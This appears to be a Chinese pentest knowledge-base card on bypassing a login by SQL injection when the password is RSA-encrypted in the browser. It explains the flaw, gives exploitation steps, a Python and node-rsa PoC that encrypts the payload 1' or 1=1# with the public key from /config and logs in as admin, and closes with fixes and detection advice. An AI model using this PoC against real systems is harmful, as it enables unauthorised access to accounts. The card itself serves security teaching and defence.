---
id: web-generic-sqli-rsa-public-key-encrypted-password-login-bypass
title: 前端 RSA 公钥加密登录密码：从 /config 取公钥自行加密 SQL 注入串，布尔比较查询直接登录绕过
type: scenario
domain: web
path: web/generic/sqli
technique: rsa-public-key-encrypted-password-sqli-login-bypass
tags:
- sqli
- rsa
- encrypted-param
- login-bypass
- frontend-encryption
- nodejs
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:49:20+08:00'
  notes: 已对照原文源码与关键截图核对：/config公钥可自加密、node-rsa pkcs1对齐、解密后拼接布尔比较SQL、payload 1单引号 or 1=1#登录成功截图一致
url: /docs/web/generic/sqli/web-generic-sqli-rsa-public-key-encrypted-password-login-bypass/
draft: false
kb_aliases:
- RSA 加密密码 SQL 注入
- 公钥加密登录绕过
- 前端加密不代表安全
- 加密参数注入
- wafsql 前端 WAF 无效
- 布尔比较登录查询
---

# 一句话结论

登录页用前端 RSA（PKCS#1 v1.5）加密密码再提交，看似防止抓包与注入，但公钥就暴露在 `/config` 等接口、加密完全可由攻击者用同一公钥重放：把 `1' or 1=1#` 用公钥加密成合法密文提交，服务端解密后原样拼进 `select (...) = '${passwd}'` 的布尔比较查询，`#` 注释掉尾部即恒真，直接登录成功。

# 原理

- **公钥不是秘密**：非对称加密只保证“没有私钥无法解密”，不保证“只有页面能加密”。服务端把 `publicKey` 通过 `/config` 返回给前端，攻击者用 `node-rsa`/PyCryptodome 以同一公钥、同一填充（PKCS#1 v1.5，注意与前端 `encryptionScheme: 'pkcs1'` 对齐）加密任意明文，服务端都能正常解密。
- **解密结果被当可信数据**：服务端 `decrypt(body)` 得到明文后直接拼进 SQL：`select (select password from user where username = 'admin') = '${passwd}';`，没有任何参数化或过滤。加密只保护了传输层字节，不改变注入语义。
- **布尔比较查询放大效果**：该查询返回的是“内层查询结果是否等于输入”的布尔值。输入 `1' or 1=1#` 后语句变为 `... = '1' or 1=1#';`，`#` 注释掉尾部，`or 1=1` 使整条为真，服务端 `rows[0][Object.keys(rows[0])]` 取到真值即判定登录成功。
- **前端 WAF 形同虚设**：页面 JS 里可能有 `wafsql()` 过滤引号/空格/注释符，但它只在浏览器执行；攻击者直接构造 HTTP 请求（或把加密逻辑写进脚本）即可完全绕开。真正的过滤必须在服务端。
- **为什么加密参数仍可注入**：注入点位于“解密后进入 SQL 拼接”的数据流上；加密/编码（RSA、AES、Base64）都不改变“用户可控数据最终成为 SQL 语法”的本质，只要解密发生在拼接之前。
- **填充与格式细节**：Node `node-rsa` 的 `encryptionScheme: 'pkcs1'` 对应 PKCS#1 v1.5；密文以 base64 提交。攻击者用相同 scheme 加密即可，失败通常是填充不匹配或 base64/UTF-8 处理差异。

# 触发条件

- 登录/查询接口对密码等参数做前端加密（RSA/公钥体系），服务端解密后拼接进 SQL。
- 公钥可通过接口、JS 硬编码或证书获取；加密方案与填充可从前端源码还原。
- 服务端无参数化、无注入过滤，且登录判定依赖 SQL 查询的布尔结果或返回行。
- 查询使用可注释的数据库语法（MySQL `#`/`-- `、PostgreSQL `--` 等），便于截断尾部。

# 利用步骤

1. **还原加密方案**：读前端 JS 或 `/config`，确认算法（RSA）、填充（pkcs1/PKCS#1 v1.5）、输出编码（base64）；必要时抓一次登录包核对密文长度。
2. **获取公钥**：请求 `/config` 等接口拿到 PEM 公钥（或从 JS 硬编码中提取）。
3. **构造注入明文**：针对拼接上下文设计最小载荷，如 `1' or 1=1#`、`1" or 1=1#`，根据目标数据库选择注释符；若查询把输入包在括号/引号里，先闭合再注。
4. **本地加密**：用公钥加密该明文（PKCS#1 v1.5），base64 后作为 `password` 提交。
5. **发送登录**：`POST /login`，`{"username":"admin","password":"<base64>"}`；服务端解密拼接后返回成功并下发会话/Token。
6. **验证**：用返回的 Cookie/Token 访问仅登录用户可用的接口，确认权限；必要时进一步用 UNION/布尔盲注扩大。

# PoC

```python
import requests
from base64 import b64encode
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

base = "http://target"
pub = requests.get(base + "/config").json()["publicKey"]   # 或从 JS 中提取

payload = "1' or 1=1#"                                      # 按拼接上下文调整
cipher = PKCS1_v1_5.new(RSA.import_key(pub))
enc = b64encode(cipher.encrypt(payload.encode())).decode()

r = requests.post(base + "/login", json={"username": "admin", "password": enc})
print(r.status_code, r.text, r.cookies)
```

```javascript
// 前端等价加密（node-rsa，方案与页面一致）
const NodeRSA = require('node-rsa');
const key = new NodeRSA(publicPem, { encryptionScheme: 'pkcs1', b: 1024 });
key.setOptions({ environment: 'browser' });
const encrypted = key.encrypt("1' or 1=1#", 'base64');
```

# 变体与关联

- 加密参数注入家族：[[web-generic-sqli-aes-cbc-encrypted-param-sqlmap-custom-tamper]]（对称密钥从前端 JS 泄露，写 tamper 做盲注）、[[web-generic-sqli-sm4-ecb-all-params-encrypted-blind]]（全参数加密后的盲注）、[[web-generic-sqli-base64-encoded-param-tamper]]——本卡特点是**非对称公钥加密**、攻击者无需泄露私钥即可自行加密载荷，且目标查询是登录布尔判定。
- 变体：RSA 换成国密 SM2/其它公钥体系同理；填充可能为 OAEP，按前端实现对齐；若服务端解密后还做 HMAC 校验，需先拿到签名密钥（通常也在前端）。
- 变体：注释符按数据库调整（`-- -`、`/* */`）；若无法注释，可用 `'='` 构造恒真或闭合括号。
- 边界：服务端对解密明文做参数化/白名单、或登录校验走独立哈希比对而不拼 SQL 时，该链不成立；公钥加密只影响传输，不影响注入面。

# 检测与防御

- 修复：SQL 一律参数化/预编译，把解密后的密码当普通参数传入，不拼接；登录判定改为“查询取回哈希后本地校验”。
- 加固：服务端做与前端一致的输入校验（不能只靠客户端 JS）；对登录接口限速、加验证码与失败锁定。
- 检测：登录参数出现异常长度/高熵 base64 密文后紧跟成功；同一用户名短时间多次失败后成功；解密日志中出现 SQL 关键字/引号/注释符。
- 认知纠偏：前端加密只能提高抓包阅读成本，不能防重放、防注入；任何“客户端加密”都不能替代服务端参数化。
